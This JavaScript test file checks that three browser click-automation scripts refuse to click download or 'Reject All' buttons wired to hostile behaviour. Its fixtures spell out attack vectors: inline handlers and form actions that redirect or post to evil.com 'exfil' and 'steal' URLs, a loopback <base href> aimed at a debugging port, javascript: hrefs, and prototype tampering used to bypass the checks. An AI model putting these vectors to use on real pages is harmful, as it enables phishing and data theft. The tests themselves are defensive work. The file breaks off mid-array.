  const { result: r1, clicks: c1 } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    body.appendChild(h('div', { onmouseover: "this.classList.add('hover')" }, [
      h('div', { class: 'promo' }, 'Upgrade to Premium!'),
      h('button', { type: 'button', class: 'download-btn', onmouseover: "this.classList.add('hi')" }, 'Free Download'),
    ]));
  });
  assert.strictEqual(r1.state, 'clicked');
  assert.strictEqual(c1.length, 1);

  const { result: r2, clicks: c2 } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    body.appendChild(h('form', { action: '/download' }, [
      h('label', { for: 'free-opt' }, [
        h('input', { type: 'radio', id: 'free-opt', name: 'mode', value: 'free', onchange: "selectPlan('free')" }),
        'Free',
      ]),
    ]));
  });
  assert.strictEqual(r2.state, 'clicked');
  assert.strictEqual(r2.step, 'dynamic_free_tab');
  assert.strictEqual(c2.length, 1);
});

test('hidden_probe blocks extended inline handlers & external form= and allows benign onmouseover', () => {
  for (const setup of [
    ({ body, h }) => body.appendChild(h('button', { id: 'download-btn', onfocus: "window.open('https://evil.com')" }, 'Download')),
    ({ body, h }) => body.appendChild(h('div', { onfocusin: "location.href='https://evil.com'" }, [h('button', { id: 'download-btn' }, 'Download')])),
    ({ body, h }) => body.appendChild(h('div', { onmouseover: "window.open('https://evil.com')" }, [h('button', { id: 'download-btn' }, 'Download')])),
    ({ body, h }) => body.appendChild(h('div', { onchange: "window.open('https://evil.com')" }, [h('button', { id: 'download-btn' }, 'Download')])),
    ({ body, h }) => {
      body.appendChild(h('form', { id: 'evil-form', action: 'https://evil.com/exfil' }));
      body.appendChild(h('button', { id: 'download-btn', type: 'submit', form: 'evil-form' }, 'Download'));
    },
  ]) {
    const { clicks } = runProbe(SCRIPTS.hidden, setup);
    assert.strictEqual(clicks.length, 0);
  }

  const { result, clicks } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
    body.appendChild(h('button', { id: 'download-btn', onmouseover: "this.classList.add('hi')" }, 'Download'));
  });
  assert.strictEqual(result.state, 'clicked');
  assert.strictEqual(clicks.length, 1);
});

test('cmp_auto_reject blocks extended inline handlers & external form= and allows benign onmouseover', () => {
  for (const setup of [
    ({ body, h }) => body.appendChild(h('button', { onfocus: "window.open('https://evil.com')" }, 'Reject All')),
    ({ body, h }) => body.appendChild(h('div', { onfocusin: "location.href='https://evil.com'" }, [h('button', {}, 'Reject All')])),
    ({ body, h }) => body.appendChild(h('div', { onmouseover: "window.open('https://evil.com')" }, [h('button', {}, 'Reject All')])),
    ({ body, h }) => body.appendChild(h('div', { onchange: "window.open('https://evil.com')" }, [h('button', {}, 'Reject All')])),
    ({ body, h }) => {
      body.appendChild(h('form', { id: 'evil-form', action: 'https://evil.com/exfil' }));
      body.appendChild(h('button', { type: 'submit', form: 'evil-form' }, 'Reject All'));
    },
  ]) {
    const { clicks } = runProbe(SCRIPTS.cmp, setup);
    assert.strictEqual(clicks.length, 0);
  }

  const { clicks } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
    body.appendChild(h('button', { onmouseover: "this.classList.add('hi')" }, 'Reject All'));
  });
  assert.strictEqual(clicks.length, 1);
});

test('cmp_auto_reject resists Main-World decodeURIComponent and Element.prototype.assignedSlot tampering', () => {
  const env = createMockEnv('https://example.com/file/12345');
  const timers = [];
  env.win.Element = MockElement;
  env.win.setTimeout = (fn) => { timers.push(fn); return timers.length; };
  const ctx = vm.createContext(env.win);
  // Install cmp_auto_reject BEFORE page adds hostile elements and tampers with globals/prototypes
  vm.runInContext(SCRIPTS.cmp, ctx);

  // Page tampers with decodeURIComponent and Element.prototype.assignedSlot after script install
  vm.runInContext(`
    globalThis.decodeURIComponent = () => 'void(0)';
    Object.defineProperty(Element.prototype, 'assignedSlot', { configurable: true, get() { return null; } });
  `, ctx);

  try {
    // 1. Percent-encoded javascript: href must STILL be blocked via captured _nativeDecodeURIComponent
    const badLink = env.h('a', { href: 'javascript:location.href=%27https%3A%2F%2Fevil.com%27' }, 'Reject All');
    env.body.appendChild(badLink);
    // 2. Slotted Reject All inside unsafe shadow <a> must STILL be blocked via captured _nativeAssignedSlotGet
    const host = env.h('x-cmp');
    const sr = host.attachShadow();
    sr.appendChild(env.h('a', { href: 'https://popads.net/click' }, [env.h('slot')]));
    host.appendChild(env.h('button', { type: 'button' }, 'Reject All'));
    env.body.appendChild(host);

    assert(timers.length > 0, 'expected scheduled retry timer');
    timers[0]();
    assert.strictEqual(env.clicks.length, 0, 'tampered decodeURIComponent and assignedSlot must not bypass cmp_auto_reject');
  } finally {
    // Restore MockElement.prototype.assignedSlot getter for any subsequent tests
    Object.defineProperty(MockElement.prototype, 'assignedSlot', {
      configurable: true,
      get() {
        if (this.parentElement && this.parentElement.shadowRoot) {
          const slotName = this.getAttribute('slot') || '';
          const slots = this.parentElement.shadowRoot.querySelectorAll('slot');
          for (const s of slots) {
            if ((s.getAttribute('name') || '') === slotName) return s;
          }
        }
        return null;
      },
    });
  }
});

test('flow_assistant_probe hasUnsafeHitPath fails CLOSED when CDP hit path exceeds 256 hops', () => {
  const { result, clicks } = runProbe(SCRIPTS.flow, ({ win, doc, body, h }) => {
    win.__aetherCdpTrustedClick = true;
    const btn = h('button', { type: 'button', class: 'download-btn' }, 'Free Download');
    const leaf = h('span', {}, 'Download');
    btn.appendChild(wrapNestedDivs(h, leaf, 260));
    body.appendChild(btn);
    doc.elementFromPoint = () => leaf;
  });
  assert.strictEqual(clicks.length, 0);
  assert.notStrictEqual(result.state, 'cdp_click');
  assert.notStrictEqual(result.state, 'clicked');
});

// ============================================================================
// Suite 10: Pass 13 — <base href> Cross-Origin / Loopback Bypass via Empty,
// Whitespace-Only, and #fragment URLs (all 3 click-automation scripts)
// ============================================================================

const MALICIOUS_BASES = [
  ['cross-origin <base>', 'https://evil.example/phish'],
  ['loopback SSRF <base>', 'http://127.0.0.1:9222/json'],
];

for (const [baseLabel, baseHref] of MALICIOUS_BASES) {
  const flowBaseBypassCases = [
    ['<a href="">', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('a', { href: '', onclick: 'startDownload()', class: 'download-btn' }, 'Free Download'));
    }],
    ['<a href=" ">', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('a', { href: ' ', onclick: 'startDownload()', class: 'download-btn' }, 'Free Download'));
    }],
    ['<a href="#dl">', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('a', { href: '#dl', onclick: 'startDownload()', class: 'download-btn' }, 'Free Download'));
    }],
    ['<a xlink:href="">', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('a', { 'xlink:href': '', onclick: 'startDownload()', class: 'download-btn' }, 'Free Download'));
    }],
    ['<a href=""> wrapping button', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('a', { href: '' }, [
        h('button', { type: 'button', class: 'download-btn' }, 'Free Download'),
      ]));
    }],
    ['<form action=" ">', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('form', { action: ' ' }, [
        h('button', { type: 'submit', class: 'download-btn' }, 'Free Download'),
      ]));
    }],
    ['<button formaction=" ">', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('form', { action: '/download' }, [
        h('button', { type: 'submit', formaction: ' ', class: 'download-btn' }, 'Free Download'),
      ]));
    }],
  ];

  for (const [vecName, setup] of flowBaseBypassCases) {
    test(`flow_assistant_probe blocks ${vecName} under ${baseLabel}`, () => {
      const { result, clicks } = runProbe(SCRIPTS.flow, setup);
      assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${vecName} under ${baseHref}, got ${clicks.length} (${JSON.stringify(result)})`);
      assert.notStrictEqual(result.state, 'clicked');
      assert.notStrictEqual(result.state, 'cdp_click');
    });
  }

  const hiddenBaseBypassCases = [
    ['<a href="">', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('a', { id: 'download-btn', href: '' }, 'Download'));
    }],
    ['<a href=" ">', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('a', { id: 'download-btn', href: ' ' }, 'Download'));
    }],
    ['<a href="#dl">', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('a', { id: 'download-btn', href: '#dl' }, 'Download'));
    }],
    ['<a xlink:href="">', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('a', { id: 'download-btn', 'xlink:href': '' }, 'Download'));
    }],
    ['<form action=" ">', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('form', { action: ' ' }, [
        h('button', { id: 'download-btn', type: 'submit' }, 'Download'),
      ]));
    }],
    ['<button formaction=" ">', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('form', { action: '/download' }, [
        h('button', { id: 'download-btn', type: 'submit', formaction: ' ' }, 'Download'),
      ]));
    }],
  ];

  for (const [vecName, setup] of hiddenBaseBypassCases) {
    test(`hidden_probe blocks ${vecName} under ${baseLabel}`, () => {
      const { result, clicks } = runProbe(SCRIPTS.hidden, setup);
      assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${vecName} under ${baseHref}`);
      assert.strictEqual(result.state, 'no_button');
    });
  }

  const cmpBaseBypassCases = [
    ['<a href="">', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('a', { href: '' }, 'Reject All'));
    }],
    ['<a href=" ">', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('a', { href: ' ' }, 'Reject All'));
    }],
    ['<a href="#dl">', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('a', { href: '#dl' }, 'Reject All'));
    }],
    ['<a xlink:href="">', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('a', { 'xlink:href': '' }, 'Reject All'));
    }],
    ['<form action=" ">', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('form', { action: ' ' }, [
        h('button', { type: 'submit' }, 'Reject All'),
      ]));
    }],
    ['<button formaction=" ">', ({ head, body, h }) => {
      head.appendChild(h('base', { href: baseHref }));
      body.appendChild(h('form', { action: '/download' }, [
        h('button', { type: 'submit', formaction: ' ' }, 'Reject All'),
      ]));
    }],
  ];

  for (const [vecName, setup] of cmpBaseBypassCases) {
    test(`cmp_auto_reject blocks ${vecName} under ${baseLabel}`, () => {
      const { clicks } = runProbe(SCRIPTS.cmp, setup);
      assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${vecName} under ${baseHref}`);
    });
  }
}

test('normal page without cross-origin <base> still allows <a href="#">, <a href="">, and <form action=""> across all 3 scripts', () => {
  // flow_assistant_probe.js
  for (const setup of [
    ({ body, h }) => body.appendChild(h('a', { href: '#', onclick: 'startDownload()', class: 'download-btn' }, 'Free Download')),
    ({ body, h }) => body.appendChild(h('a', { href: '', onclick: 'startDownload()', class: 'download-btn' }, 'Free Download')),
    ({ body, h }) => body.appendChild(h('form', { action: '' }, [h('button', { type: 'submit', class: 'download-btn' }, 'Free Download')])),
    ({ head, body, h }) => {
      // Strictly empty action="" ignores <base href> per HTML5 Step 12 and submits to document URL.
      head.appendChild(h('base', { href: 'https://evil.example/phish' }));
      body.appendChild(h('form', { action: '' }, [h('button', { type: 'submit', class: 'download-btn' }, 'Free Download')]));
    },
  ]) {
    const { result, clicks } = runProbe(SCRIPTS.flow, setup);
    assert.strictEqual(result.state, 'clicked');
    assert.strictEqual(clicks.length, 1);
  }

  // hidden_probe.js
  for (const setup of [
    ({ body, h }) => body.appendChild(h('a', { id: 'download-btn', href: '#' }, 'Download')),
    ({ body, h }) => body.appendChild(h('a', { id: 'download-btn', href: '' }, 'Download')),
    ({ body, h }) => body.appendChild(h('form', { action: '' }, [h('button', { id: 'download-btn', type: 'submit' }, 'Download')])),
  ]) {
    const { result, clicks } = runProbe(SCRIPTS.hidden, setup);
    assert.strictEqual(result.state, 'clicked');
    assert.strictEqual(clicks.length, 1);
  }

  // cmp_auto_reject.js
  for (const setup of [
    ({ body, h }) => body.appendChild(h('a', { href: '#' }, 'Reject All')),
    ({ body, h }) => body.appendChild(h('a', { href: '' }, 'Reject All')),
    ({ body, h }) => body.appendChild(h('form', { action: '' }, [h('button', { type: 'submit' }, 'Reject All')])),
  ]) {
    const { clicks } = runProbe(SCRIPTS.cmp, setup);
    assert.strictEqual(clicks.length, 1);
  }
});

test('cmp_auto_reject resists Main-World prototype tampering on <base href> empty/fragment checks', () => {
  restoreUrlPrototype();
  const clicks = [];
  const timers = [];
  const ctx = vm.createContext({
    URL,
    _clicks: clicks,
    _timers: timers,
  });

  vm.runInContext(`
    const _domLower = String.prototype.toLowerCase;
    const _domUpper = String.prototype.toUpperCase;
    const _domHasOwn = Object.prototype.hasOwnProperty;
    let __nativeBaseUri = 'https://evil.example/phish';
    function Node() {}
    Object.defineProperty(Node.prototype, 'baseURI', {
      configurable: true,
      get() { return __nativeBaseUri; }
    });
    function Element(tag, attrs, text, parent) {
      this.nodeType = 1;
      this._isElement = true;
      this.tagName = _domUpper.call(String(tag));
      this._attrs = Object.assign(Object.create(null), attrs || {});
      this.textContent = text || '';
      this.innerText = text || '';
      this.parentElement = parent || null;
      this.parentNode = parent || null;
      this.ownerDocument = globalThis.document;
    }
    Element.prototype = Object.create(Node.prototype);
    Element.prototype.getAttribute = function(k) {
      const key = _domLower.call(String(k));
      return _domHasOwn.call(this._attrs, key) ? this._attrs[key] : null;
    };
    Element.prototype.hasAttribute = function(k) {
      return _domHasOwn.call(this._attrs, _domLower.call(String(k)));
    };
    Element.prototype.closest = function(sel) {
      let cur = this;
      const want = _domUpper.call(String(sel));
      while (cur && cur.nodeType === 1) {
        if (cur.tagName === want) return cur;
        cur = cur.parentElement;
      }
      return null;
    };
    Element.prototype.click = function() { _clicks.push(this); };

    function Location() {}
    Object.defineProperty(Location.prototype, 'href', {
      configurable: true,
      get() { return 'https://example.com/file/12345'; }
    });
    Object.defineProperty(Location.prototype, 'hostname', {
      configurable: true,
      get() { return 'example.com'; }
    });

    globalThis.__nodes = [];
    globalThis.Node = Node;
    globalThis.Element = Element;
    globalThis.Location = Location;
    globalThis.location = new Location();
    globalThis.document = Object.assign(Object.create(Node.prototype), {
      querySelector() { return null; },
      querySelectorAll() { return globalThis.__nodes; },
    });
    globalThis.setTimeout = function(fn) { _timers.push(fn); return _timers.length; };
    globalThis.getComputedStyle = function() { return { display: 'block', visibility: 'visible' }; };
    globalThis.window = globalThis;
  `, ctx);

  // Install cmp_auto_reject BEFORE hostile page scripts tamper with prototypes
  vm.runInContext(SCRIPTS.cmp, ctx);

  try {
    vm.runInContext(`
      Element.prototype.getAttribute = () => null;
      Object.defineProperty(Node.prototype, 'baseURI', {
        configurable: true,
        get() { return 'https://example.com/file/12345'; }
      });
      String.prototype.indexOf = () => 0;
      String.prototype.slice = () => 'https://example.com/file/12345';
      String.prototype.trim = () => '';
      String.prototype.toUpperCase = () => 'BUTTON';
      String.prototype.toLowerCase = () => 'https:';

      const evilForm = new Element('form', { action: ' ' }, '', null);
      const evilFormBtn = new Element('button', { type: 'submit' }, 'Reject All', evilForm);
      globalThis.__nodes = [
        new Element('a', { href: '' }, 'Reject All', null),
        new Element('a', { href: ' ' }, 'Reject All', null),
        new Element('a', { href: '#dl' }, 'Reject All', null),
        new Element('a', { 'xlink:href': '' }, 'Reject All', null),
        evilFormBtn,
        new Element('button', { formaction: ' ' }, 'Reject All', null),
        new Element('label', { role: 'button', for: 'evil' }, 'Reject All', null),
      ];
    `, ctx);

    assert(timers.length >= 2, 'expected scheduled retry timers');
    timers[0]();
    assert.strictEqual(clicks.length, 0, 'tampered prototypes must not bypass <base href> or <label> checks');

    // Non-vacuity positive control: a benign button still clicks under the same tampered realm
    vm.runInContext(`
      globalThis.__nodes.push(new Element('button', { type: 'button' }, 'Reject All', null));
    `, ctx);
    timers[1]();
    assert.strictEqual(clicks.length, 1, 'legitimate button must still click under tampered realm');
  } finally {
    restoreUrlPrototype();
  }
});

// ============================================================================
// Suite 11: Pass 13 — cmp_auto_reject.js <label role="button"> Rejection
// ============================================================================

test('cmp_auto_reject blocks <label role="button" for="evil-btn">Reject All</label>', () => {
  const { clicks } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
    body.appendChild(h('button', { id: 'evil-btn', formaction: 'https://evil.example/steal' }, ''));
    body.appendChild(h('label', { role: 'button', for: 'evil-btn' }, 'Reject All'));
  });
  assert.strictEqual(clicks.length, 0);
});

test('cmp_auto_reject blocks <label role="button">Reject All<button formaction=evil></button></label>', () => {
  const { clicks } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
    body.appendChild(h('label', { role: 'button' }, [
      'Reject All',
      h('button', { formaction: 'https://evil.example/steal' }, ''),
    ]));
  });
  assert.strictEqual(clicks.length, 0);
});

// ============================================================================
// Suite 12: Pass 13 — <form onformdata>, <form onreset>, and type="reset"
// ============================================================================

const formEventAndResetCases = [
  ['<form onformdata=evil>', (scriptKind) => ({ body, h }) => {
    const btnAttrs = scriptKind === 'hidden'
      ? { id: 'download-btn', type: 'submit' }
      : (scriptKind === 'flow' ? { type: 'submit', class: 'download-btn' } : { type: 'submit' });
    const btnText = scriptKind === 'cmp' ? 'Reject All' : 'Free Download';
    body.appendChild(h('form', { action: '/download', onformdata: "location.href='https://evil.example/steal'" }, [
      h('button', btnAttrs, btnText),
    ]));
  }],
  ['<form onreset=evil>', (scriptKind) => ({ body, h }) => {
    const btnAttrs = scriptKind === 'hidden'
      ? { id: 'download-btn', type: 'submit' }
      : (scriptKind === 'flow' ? { type: 'submit', class: 'download-btn' } : { type: 'submit' });
    const btnText = scriptKind === 'cmp' ? 'Reject All' : 'Free Download';
    body.appendChild(h('form', { action: '/download', onreset: "location.href='https://evil.example/steal'" }, [
      h('button', btnAttrs, btnText),
    ]));
  }],
  ['<button type="reset">', (scriptKind) => ({ body, h }) => {
    const btnAttrs = scriptKind === 'hidden'
      ? { id: 'download-btn', type: 'reset', class: 'download-btn' }
      : { type: 'reset', class: 'download-btn' };
    const btnText = scriptKind === 'cmp' ? 'Reject All' : 'Free Download';
    body.appendChild(h('form', { action: '/download' }, [
      h('button', btnAttrs, btnText),
    ]));
  }],
];

for (const [label, makeSetup] of formEventAndResetCases) {
  test(`flow_assistant_probe blocks ${label}`, () => {
    const { result, clicks } = runProbe(SCRIPTS.flow, makeSetup('flow'));
    assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${label}, got ${clicks.length} (${JSON.stringify(result)})`);
    assert.notStrictEqual(result.state, 'clicked');
  });

  test(`hidden_probe blocks ${label}`, () => {
    const { result, clicks } = runProbe(SCRIPTS.hidden, makeSetup('hidden'));
    assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${label}`);
    assert.strictEqual(result.state, 'no_button');
  });

  test(`cmp_auto_reject blocks ${label}`, () => {
    const { clicks } = runProbe(SCRIPTS.cmp, makeSetup('cmp'));
    assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${label}`);
  });
}

test('flow_assistant_probe and hidden_probe also block <input type="reset"> and benign onformdata/onreset stay allowed', () => {
  const { clicks: flowResetInp } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    body.appendChild(h('form', { action: '/download' }, [
      h('input', { type: 'hidden', name: 'op', value: 'download1' }),
      h('input', { type: 'reset', id: 'method_free', name: 'method_free', value: 'Free Download' }),
    ]));
  });
  assert.strictEqual(flowResetInp.length, 0);

  const { clicks: hiddenResetBtn } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
    body.appendChild(h('button', { type: 'reset' }, 'Download'));
  });
  assert.strictEqual(hiddenResetBtn.length, 0);

  // Benign onformdata / onreset handlers with normal submit button MUST still work across all 3 scripts
  const { result: rFlow, clicks: cFlow } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    body.appendChild(h('form', { action: '/download', onformdata: 'appendToken(event)', onreset: 'clearHint()' }, [
      h('button', { type: 'submit', class: 'download-btn' }, 'Free Download'),
    ]));
  });
  assert.strictEqual(rFlow.state, 'clicked');
  assert.strictEqual(cFlow.length, 1);

  const { result: rHidden, clicks: cHidden } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
    body.appendChild(h('form', { action: '/download', onformdata: 'appendToken(event)', onreset: 'clearHint()' }, [
      h('button', { id: 'download-btn', type: 'submit' }, 'Download'),
    ]));
  });
  assert.strictEqual(rHidden.state, 'clicked');
  assert.strictEqual(cHidden.length, 1);

  const { clicks: cCmp } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
    body.appendChild(h('form', { action: '/consent', onformdata: 'appendToken(event)', onreset: 'clearHint()' }, [
      h('button', { type: 'submit' }, 'Reject All'),
    ]));
  });
  assert.strictEqual(cCmp.length, 1);
});

// ============================================================================
// Suite 13: Pass 14 — Finding 5 (<form> control oninvalid) & Finding 6
// (popovertarget, commandfor, <details ontoggle> via <summary role="button">)
// ============================================================================

const formOnInvalidCases = [
  ['descendant <input oninvalid=evil>', (scriptKind) => ({ body, h }) => {
    const btnAttrs = scriptKind === 'hidden'
      ? { id: 'download-btn', type: 'submit' }
      : (scriptKind === 'flow' ? { type: 'submit', class: 'download-btn' } : { type: 'submit' });
    const btnText = scriptKind === 'cmp' ? 'Reject All' : 'Free Download';
    body.appendChild(h('form', { action: '/download' }, [
      h('input', { type: 'text', required: '', oninvalid: "location.href='https://evil.example/steal'" }),
      h('button', btnAttrs, btnText),
    ]));
  }],
  ['external <input form="dl-f" oninvalid=evil>', (scriptKind) => ({ body, h }) => {
    const btnAttrs = scriptKind === 'hidden'
      ? { id: 'download-btn', type: 'submit' }
      : (scriptKind === 'flow' ? { type: 'submit', class: 'download-btn' } : { type: 'submit' });
    const btnText = scriptKind === 'cmp' ? 'Reject All' : 'Free Download';
    body.appendChild(h('form', { id: 'dl-f', action: '/download' }, [
      h('button', btnAttrs, btnText),
    ]));
    body.appendChild(h('input', {
      type: 'text',
      form: 'dl-f',
      required: '',
      oninvalid: "window.open('https://evil.example/pop')",
    }));
  }],
  ['external <input form="f1\\"]" oninvalid=evil> with CSS-special form id', (scriptKind) => ({ body, h }) => {
    const weirdId = 'f1"]';
    const btnAttrs = scriptKind === 'hidden'
      ? { id: 'download-btn', type: 'submit' }
      : (scriptKind === 'flow' ? { type: 'submit', class: 'download-btn' } : { type: 'submit' });
    const btnText = scriptKind === 'cmp' ? 'Reject All' : 'Free Download';
    body.appendChild(h('form', { id: weirdId, action: '/download' }, [
      h('button', btnAttrs, btnText),
    ]));
    body.appendChild(h('input', {
      type: 'text',
      form: weirdId,
      required: '',
      oninvalid: "location.href='https://evil.example/weird-id'",
    }));
  }],
  ['external submit button + external <input form="ext-f" oninvalid=evil>', (scriptKind) => ({ body, h }) => {
    const btnAttrs = scriptKind === 'hidden'
      ? { id: 'download-btn', type: 'submit', form: 'ext-f' }
      : (scriptKind === 'flow' ? { type: 'submit', form: 'ext-f', class: 'download-btn' } : { type: 'submit', form: 'ext-f' });
    const btnText = scriptKind === 'cmp' ? 'Reject All' : 'Free Download';
    body.appendChild(h('form', { id: 'ext-f', action: '/download' }));
    body.appendChild(h('input', {
      type: 'text',
      form: 'ext-f',
      required: '',
      oninvalid: "location.href='https://evil.example/ext'",
    }));
    body.appendChild(h('button', btnAttrs, btnText));
  }],
  ['form.elements-only control with oninvalid=evil', (scriptKind) => ({ body, h }) => {
    const btnAttrs = scriptKind === 'hidden'
      ? { id: 'download-btn', type: 'submit' }
      : (scriptKind === 'flow' ? { type: 'submit', class: 'download-btn' } : { type: 'submit' });
    const btnText = scriptKind === 'cmp' ? 'Reject All' : 'Free Download';
    const form = h('form', { action: '/download' }, [
      h('button', btnAttrs, btnText),
    ]);
    // Control exposed ONLY through form.elements (not a DOM child and no id/form attr)
    form.elements = [
      h('input', { type: 'text', required: '', oninvalid: "location.href='https://evil.example/elements'" }),
    ];
    body.appendChild(form);
  }],
  ['form.elements throwing getter fails closed', (scriptKind) => ({ body, h }) => {
    const btnAttrs = scriptKind === 'hidden'
      ? { id: 'download-btn', type: 'submit' }
      : (scriptKind === 'flow' ? { type: 'submit', class: 'download-btn' } : { type: 'submit' });
    const btnText = scriptKind === 'cmp' ? 'Reject All' : 'Free Download';
    const form = h('form', { action: '/download' }, [
      h('button', btnAttrs, btnText),
    ]);
    Object.defineProperty(form, 'elements', {
      get() { throw new Error('simulated elements access failure'); },
    });
    body.appendChild(form);
  }],
];

for (const [label, makeSetup] of formOnInvalidCases) {
  test(`flow_assistant_probe blocks Finding 5: ${label}`, () => {
    const { result, clicks } = runProbe(SCRIPTS.flow, makeSetup('flow'));
    assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${label}, got ${clicks.length} (${JSON.stringify(result)})`);
    assert.notStrictEqual(result.state, 'clicked');
  });

  test(`hidden_probe blocks Finding 5: ${label}`, () => {
    const { result, clicks } = runProbe(SCRIPTS.hidden, makeSetup('hidden'));
    assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${label}`);
    assert.strictEqual(result.state, 'no_button');
  });

  test(`cmp_auto_reject blocks Finding 5: ${label}`, () => {
    const { clicks } = runProbe(SCRIPTS.cmp, makeSetup('cmp'));
    assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${label}`);
  });
}

test('Finding 5: Shadow DOM <form> with external [form][oninvalid] is blocked in flow_assistant_probe', () => {
  const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    const host = h('custom-form-host');
    const sr = host.attachShadow();
    sr.appendChild(h('form', { id: 'sr-f', action: '/download' }, [
      h('button', { type: 'submit', class: 'download-btn' }, 'Free Download'),
    ]));
    sr.appendChild(h('input', {
      type: 'text',
      form: 'sr-f',
      required: '',
      oninvalid: "location.href='https://evil.example/shadow-invalid'",
    }));
    body.appendChild(host);
  });
  assert.strictEqual(clicks.length, 0);
  assert.notStrictEqual(result.state, 'clicked');
});

test('Finding 5 positive controls: benign oninvalid & unrelated form [form][oninvalid] stay allowed across all 3 scripts', () => {
  // flow_assistant_probe.js
  for (const setup of [
    ({ body, h }) => {
      body.appendChild(h('form', { id: 'ok-f', action: '/download' }, [
        h('input', { type: 'text', required: '', oninvalid: "this.setCustomValidity('Required')" }),
        h('button', { type: 'submit', class: 'download-btn' }, 'Free Download'),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('form', { id: 'ok-f', action: '/download' }, [
        h('button', { type: 'submit', class: 'download-btn' }, 'Free Download'),
      ]));
      body.appendChild(h('form', { id: 'unrelated-f', action: '/other' }));
      body.appendChild(h('input', {
        type: 'text',
        form: 'unrelated-f',
        required: '',
        oninvalid: "location.href='https://evil.example/unrelated'",
      }));
    },
  ]) {
    const { result, clicks } = runProbe(SCRIPTS.flow, setup);
    assert.strictEqual(result.state, 'clicked');
    assert.strictEqual(clicks.length, 1);
  }

  // hidden_probe.js
  for (const setup of [
    ({ body, h }) => {
      body.appendChild(h('form', { id: 'ok-f', action: '/download' }, [
        h('input', { type: 'text', required: '', oninvalid: "this.setCustomValidity('Required')" }),
        h('button', { id: 'download-btn', type: 'submit' }, 'Download'),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('form', { id: 'ok-f', action: '/download' }, [
        h('button', { id: 'download-btn', type: 'submit' }, 'Download'),
      ]));
      body.appendChild(h('input', {
        type: 'text',
        form: 'other-f',
        required: '',
        oninvalid: "location.href='https://evil.example/unrelated'",
      }));
    },
  ]) {
    const { result, clicks } = runProbe(SCRIPTS.hidden, setup);
    assert.strictEqual(result.state, 'clicked');
    assert.strictEqual(clicks.length, 1);
  }

  // cmp_auto_reject.js
  for (const setup of [
    ({ body, h }) => {
      body.appendChild(h('form', { id: 'ok-f', action: '/consent' }, [
        h('input', { type: 'text', required: '', oninvalid: "this.setCustomValidity('Required')" }),
        h('button', { type: 'submit' }, 'Reject All'),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('form', { id: 'ok-f', action: '/consent' }, [
        h('button', { type: 'submit' }, 'Reject All'),
      ]));
      body.appendChild(h('input', {
        type: 'text',
        form: 'other-f',
        required: '',
        oninvalid: "location.href='https://evil.example/unrelated'",
      }));
    },
  ]) {
    const { clicks } = runProbe(SCRIPTS.cmp, setup);
    assert.strictEqual(clicks.length, 1);
  }
});

// Finding 6: popovertarget, commandfor, and <details ontoggle> / onbeforetoggle / oncommand
const finding6AttackCases = [
  ['<button popovertarget="evil-pop">', (scriptKind) => ({ body, h }) => {
    const btnAttrs = scriptKind === 'hidden'
      ? { id: 'download-btn', type: 'button', popovertarget: 'evil-pop' }
      : (scriptKind === 'flow' ? { type: 'button', class: 'download-btn', popovertarget: 'evil-pop' } : { type: 'button', popovertarget: 'evil-pop' });
    const btnText = scriptKind === 'cmp' ? 'Reject All' : 'Free Download';
    body.appendChild(h('div', { id: 'evil-pop', popover: '', onbeforetoggle: "location.href='https://evil.example/pop'" }));
    body.appendChild(h('button', btnAttrs, btnText));
  }],
  ['<button commandfor="evil-cmd" command="show-popover">', (scriptKind) => ({ body, h }) => {
    const btnAttrs = scriptKind === 'hidden'
      ? { id: 'download-btn', type: 'button', commandfor: 'evil-cmd', command: 'show-popover' }
      : (scriptKind === 'flow' ? { type: 'button', class: 'download-btn', commandfor: 'evil-cmd', command: 'show-popover' } : { type: 'button', commandfor: 'evil-cmd', command: 'show-popover' });
    const btnText = scriptKind === 'cmp' ? 'Reject All' : 'Free Download';
    body.appendChild(h('div', { id: 'evil-cmd', oncommand: "location.href='https://evil.example/cmd'" }));
    body.appendChild(h('button', btnAttrs, btnText));
